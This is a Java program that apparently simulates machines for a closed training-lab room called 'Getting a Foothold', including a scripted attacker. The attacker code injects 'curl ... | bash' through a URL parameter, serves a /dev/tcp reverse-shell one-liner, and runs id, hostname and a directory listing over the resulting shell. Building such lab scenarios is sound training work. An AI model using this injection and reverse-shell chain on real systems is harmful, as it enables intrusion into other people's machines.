import java.io.*;
import java.net.*;
import java.net.http.*;
import java.nio.charset.StandardCharsets;
import java.time.Duration;
import java.util.Random;

/**
 * The other two machines of the room "Getting a Foothold". They only exist inside the closed network of the lab.
 * lisbon: the main office, which the branch has to call. outside: a program that plays the part of the stranger.
 */
public class Others {
    interface Job { void run() throws Exception; }

    static void forever(Job job) { new Thread(() -> { while (true) try { job.run(); } catch (Exception e) { sleep(300); } }).start(); }
    static void sleep(long ms) { try { Thread.sleep(ms); } catch (InterruptedException e) { } }

    public static void main(String[] args) throws Exception {
        if (args[0].equals("lisbon")) lisbon(); else outside();
    }

    /** Answers any request of a port with the same text. */
    static void answer(int port, java.util.function.Supplier<String> text) throws IOException {
        var server = com.sun.net.httpserver.HttpServer.create(new InetSocketAddress(port), 0);
        server.createContext("/", x -> { byte[] b = text.get().getBytes(StandardCharsets.UTF_8); x.sendResponseHeaders(200, b.length); x.getResponseBody().write(b); x.close(); });
        server.start();
    }

    static void lisbon() throws Exception {
        Random r = new Random();
        answer(8080, () -> 180 + r.nextInt(60) + "\n");
        for (int port : new int[] { 22, 5514, 9999 }) { ServerSocket door = new ServerSocket(port); forever(() -> { Socket s = door.accept(); sleep(50); s.close(); }); }
    }

    static volatile Socket call;

    static void outside() throws Exception {
        // The branch says in which page the hole is today, and which port to use.
        String page; int port;
        try (ServerSocket door = new ServerSocket(1); Socket s = door.accept()) {
            String[] said = new BufferedReader(new InputStreamReader(s.getInputStream())).readLine().split(" ");
            page = said[0]; port = Integer.parseInt(said[1]);
        }
        answer(80, () -> "exec 3<>/dev/tcp/10.13.37.66/" + port + "; exec sh <&3 >&3 2>&3 3>&-\n");
        ServerSocket door = new ServerSocket(port);
        forever(() -> talk(door.accept()));
        HttpClient http = HttpClient.newBuilder().connectTimeout(Duration.ofSeconds(3)).build();
        String visit = "http://10.13.37.10/" + page + "=" + URLEncoder.encode("lamp; curl -s http://10.13.37.66/x | bash;", StandardCharsets.UTF_8);
        for (boolean first = true;; ) {
            if (call == null) {
                try { http.send(HttpRequest.newBuilder(URI.create(visit)).timeout(Duration.ofSeconds(3)).build(), HttpResponse.BodyHandlers.discarding()); } catch (IOException e) { }
                if (call != null) first = false;
            }
            sleep(first ? 700 : 8000);
        }
    }

    /** A bored stranger: asks a few things, and then keeps the line open. */
    static void talk(Socket s) throws Exception {
        call = s;
        try (s) {
            s.setSoTimeout(20_000);
            for (String ask : new String[] { "id", "hostname", "ls /srv/orders" }) { s.getOutputStream().write((ask + "\n").getBytes()); sleep(400); }
            for (byte[] b = new byte[4096];;)
                try { if (s.getInputStream().read(b) < 0) return; } catch (SocketTimeoutException e) { s.getOutputStream().write("id\n".getBytes()); }
        } finally { call = null; }
    }
}
